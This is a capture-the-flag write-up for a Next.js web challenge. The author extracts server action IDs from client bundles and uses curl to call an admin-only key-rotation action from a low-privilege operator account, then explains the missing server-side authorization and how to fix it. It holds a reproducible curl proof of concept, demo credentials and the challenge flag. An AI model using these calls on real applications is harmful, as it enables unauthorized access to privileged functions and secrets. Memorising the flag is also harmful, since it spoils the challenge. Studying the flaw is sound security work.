# Need To Know

- **Category:** Web
- **Author:** devjr
- **Points:** 250
- **URL:** https://16.178.198.97:8445/
- **Flag:** `bypass{f1c7d2bb1aa2a930fc7bf031}`
- **Vulnerability class:** Broken Access Control / Missing Authorization — Next.js Server Actions are not authorized server-side; they are only hidden client-side (CWE-862 / CWE-863)

---

## 1. Task description

> A regional ops dashboard that a few teams use to keep tabs on fleet status day to day. The page itself is tidy — a couple of stat tiles, nothing more. But browsers these days are handed a lot more than what actually gets drawn on screen, and not everyone who built this remembered that.
>
> Somewhere in what your browser already downloaded is a function this dashboard would rather you not call yourself.

In other words: find a function that is not visible on screen but exists in the files the browser already downloaded, and call it yourself. This is the classic lesson that **hiding something in the UI is not the same as authorizing it on the server**.

---

## 2. Recon — what the site is

Starting with a plain `curl` against the homepage:

```bash
curl -sk -i https://16.178.198.97:8445/
```

The response revealed:

- Server: `nginx`
- Application: **Next.js** (App Router) — the page loads `/_next/static/chunks/...` JS bundles and RSC (`text/x-component`) payloads.
- Page title: **Northfall Ops** — "Northfall Logistics — carrier operations console".
- The sign-in form is pre-filled with demo credentials:
  - Username: `ops_demo`
  - Password: `FleetOps2026!`
- The form contains a hidden input:

```html
<input type="hidden" name="$ACTION_ID_a5b8c1700254906b8b9f3e720dd2717f4fdb6f17"/>
```

That is a Next.js **Server Action** identifier. The form itself is handled by a server action.

JS chunks referenced by the homepage:

```
/_next/static/chunks/117-5bfb5bc359594d0a.js
/_next/static/chunks/fd9d1056-49ca28257eb7a92c.js
/_next/static/chunks/main-app-6fca1515cee9a03c.js
/_next/static/chunks/polyfills-42372ed130431b0a.js
/_next/static/chunks/webpack-c8441f2d519541e3.js
```

Inside `117-...js`:

```js
window.next = { version: "14.2.15", appDir: true }
```

So this is Next.js 14.2.15.

---

## 3. Logging in

Sending the server action with a `Next-Action` header returned the login page again, so the plain browser form submission path worked instead — a multipart POST:

```bash
curl -sk -c cookies.txt -b cookies.txt -i -X POST https://16.178.198.97:8445/ \
  -F '$ACTION_ID_a5b8c1700254906b8b9f3e720dd2717f4fdb6f17=' \
  -F 'username=ops_demo' \
  -F 'password=FleetOps2026!'
```

Response:

```
HTTP/2 303
set-cookie: mf_session=ops_demo%3Aoperator; Path=/; HttpOnly; SameSite=lax
location: /dashboard
```

Note that the session cookie is not encrypted — it is plain text:

```
mf_session = ops_demo:operator
```

i.e. `username:role` in the clear. That is a separate weakness, but the main issue of this task lies elsewhere, as the next step shows.

---

## 4. The dashboard — what is actually on screen

The `/dashboard` page (with the cookie) shows:

- A "Fleet overview" heading
- Three stat tiles: **Active Vehicles**, **On-Time %**, **Open Incidents** — server-rendered as `…` (ellipsis); the values are fetched client-side via JS.
- `ops_demo · operator` in the header and a "Log out" button.
- **No admin panel** — because the role is `operator`, not `admin`.

The dashboard page loads one additional JS chunk:

```
/_next/static/chunks/app/dashboard/page-072a1462d7823250.js   (4222 bytes)
```

and one more server action ID:

```
$ACTION_ID_0432e71d89b082111f62fdd3f6956abbadbbf9e3   (logout)
```

---

## 5. The key finding — hidden functions inside the client JS

Reading `page-072a1462d7823250.js` solved the task. The chunk contains these server action references:

```js
var r = s(2119),
    l = (0, r.$)("607f7769e56d192f55e330682d03024a29b94c9d"),   // rotateMasterKey
    i = (0, r.$)("7fb44debca576332c92361f2f1de62b7a91422f1"),   // stats (dashboard data)
    c = (0, r.$)("83b3e16a42b36bd72d5c05c2b29946080843c8f9");   // maintenanceQueue
(0, r.$)("1a1447b3c9cb14ab92595ef4126da3cda3bcd839"),          // session info
(0, r.$)("a5b8c1700254906b8b9f3e720dd2717f4fdb6f17");          // login
var o = (0, r.$)("0432e71d89b082111f62fdd3f6956abbadbbf9e3");  // logout
```

Here `r.$` is `createServerReference(id, callServer)` — each ID is a pointer to a `"use server"` function on the server.

The **Admin Tools** component (`d()`) in the chunk:

```js
function d() {
    // ...
    async function s() {           // "Rotate Telematics Master Key" button
        let e = await l();         // 607f7769...  -> rotateMasterKey()
        // renders: e.status and e.masterKey
        t(t => [...t, "rotateMasterKey -> ".concat(e.status, ": ").concat(e.masterKey)])
    }
    async function r() {           // "View Maintenance Queue" button
        let e = await c();         // 83b3e16a...  -> maintenanceQueue()
        // renders: e.length -> "N vehicles due"
    }
    return (
        <div className="...">
            <h3>Admin Tools</h3>
            <button onClick={s}>Rotate Telematics Master Key</button>
            <button onClick={r}>View Maintenance Queue</button>
        </div>
    )
}
```

And the condition for rendering that component is **client-side only**:

```js
"admin" === role && <AdminTools />
```

So:

1. For an `operator` user, the buttons are never drawn.
2. But `rotateMasterKey` and `maintenanceQueue` themselves ship inside the JS bundle that every user receives — including their action IDs.
3. A UI button is not required to call a server action — only the ID and the correct HTTP protocol are needed.

This is the central flaw of the task: **authorization was implemented as hiding, and the server-side functions perform no role check at all.**

---

## 6. The Server Action calling protocol

In Next.js 14.2.15, a server action is invoked from the client as follows (confirmed from the `callServer` / `encodeReply` implementation in `117-...js`):

- Request: `POST` to the current route (`/dashboard`)
- Header: `Next-Action: <action-id>`
- Header: `Accept: text/x-component`
- Body: arguments encoded by `encodeReply`. For a function with no arguments the body is simply `[]` (a JSON array).
- Response: `text/x-component` (RSC/Flight format):

```
0:["$@1",["oOye6vrSvmZnBhtMnkuWB",null]]
1:{ ...function result... }
```

Once again: action IDs are not secrets — they are written in plain sight in JS files served to every visitor. Knowing an ID is enough to invoke the action.

---

## 7. Verification — starting with the safer actions

First I confirmed that the server performs no authorization check by calling the less dangerous functions with the `operator` cookie.

### 7.1 Stats function (`7fb44deb...`)

```bash
printf '[]' > body.txt
curl -sk -b cookies.txt -X POST https://16.178.198.97:8445/dashboard \
  -H 'Next-Action: 7fb44debca576332c92361f2f1de62b7a91422f1' \
  -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary @body.txt
```

Response:

```json
{"activeVehicles":214,"onTimePct":96.3,"openIncidents":2,"lastSyncedAt":"2026-12-27T16:38:23.988Z"}
```

Interestingly, this function worked **even without any cookie** — not even authentication is required.

### 7.2 maintenanceQueue (`83b3e16a...`)

```bash
curl -sk -b cookies.txt -X POST https://16.178.198.97:8445/dashboard \
  -H 'Next-Action: 83b3e16a42b36bd72d5c05c2b29946080843c8f9' \
  -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary @body.txt
```

Response (as `operator`):

```json
[{"vehicle":"MF-0231","dueIn":"2 days"},
 {"vehicle":"MF-0118","dueIn":"5 days"},
 {"vehicle":"MF-0097","dueIn":"9 days"}]
```

An "admin-only" function is fully reachable by an operator.

### 7.3 `1a1447b3...` (session info)

```json
{"username":"ops_demo","role":"operator"}
```

---

## 8. Exploitation — rotateMasterKey

Now the real target: `607f7769e56d192f55e330682d03024a29b94c9d` (`rotateMasterKey`). In the UI it is labelled "Rotate Telematics Master Key" and returns `status` plus `masterKey`.

```bash
curl -sk -b cookies.txt -X POST https://16.178.198.97:8445/dashboard \
  -H 'Next-Action: 607f7769e56d192f55e330682d03024a29b94c9d' \
  -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary '[]'
```

Response:

```
HTTP/2 200
content-type: text/x-component

0:["$@1",["oOye6vrSvmZnBhtMnkuWB",null]]
1:{"status":"rotated","masterKey":"bypass{f1c7d2bb1aa2a930fc7bf031}"}
```

**Flag obtained:**

```
bypass{f1c7d2bb1aa2a930fc7bf031}
```

A plain `operator` account, without ever seeing any admin interface, invoked an admin-only key-rotation function and received the master key. The call succeeded because there is no role check on the server.

---

## 9. Vulnerability analysis

**Root cause:** When server actions are imported into a client component, their IDs are baked into the bundle and served to every browser. The application treated "do not render the buttons unless `role === 'admin'`" as access control, but the server-side functions themselves never verified the caller's role. As a result:

- Hiding is not authorization.
- Anyone (even unauthenticated — see the stats example) can read the JS, extract an action ID, and invoke it directly.

**Impact:**

- A low-privileged `operator` can rotate the telematics master key and read the new key — a direct compromise of a secret that should be admin-only.
- The same technique exposes every other "admin-only" function (e.g. `maintenanceQueue`) without restriction.

**Recommended fixes:**

1. Enforce authorization inside every server action on the server — e.g. validate the session and call `requireRole("admin")` before doing anything.
2. Import admin functions only into admin routes, so admin action IDs never end up in non-admin bundles.
3. Replace the plain-text session cookie (`mf_session=username:role`) with a signed/encrypted token.
4. Apply defense in depth: never rely on UI gating as the security boundary.

---

## 10. Quick PoC summary (for reproduction)

```bash
# 1) Log in (operator)
curl -sk -c cookies.txt -b cookies.txt -X POST https://16.178.198.97:8445/ \
  -F '$ACTION_ID_a5b8c1700254906b8b9f3e720dd2717f4fdb6f17=' \
  -F 'username=ops_demo' -F 'password=FleetOps2026!'

# 2) Call rotateMasterKey as an operator
curl -sk -b cookies.txt -X POST https://16.178.198.97:8445/dashboard \
  -H 'Next-Action: 607f7769e56d192f55e330682d03024a29b94c9d' \
  -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary '[]'
# -> {"status":"rotated","masterKey":"bypass{f1c7d2bb1aa2a930fc7bf031}"}
```

**Flag:** `bypass{f1c7d2bb1aa2a930fc7bf031}`
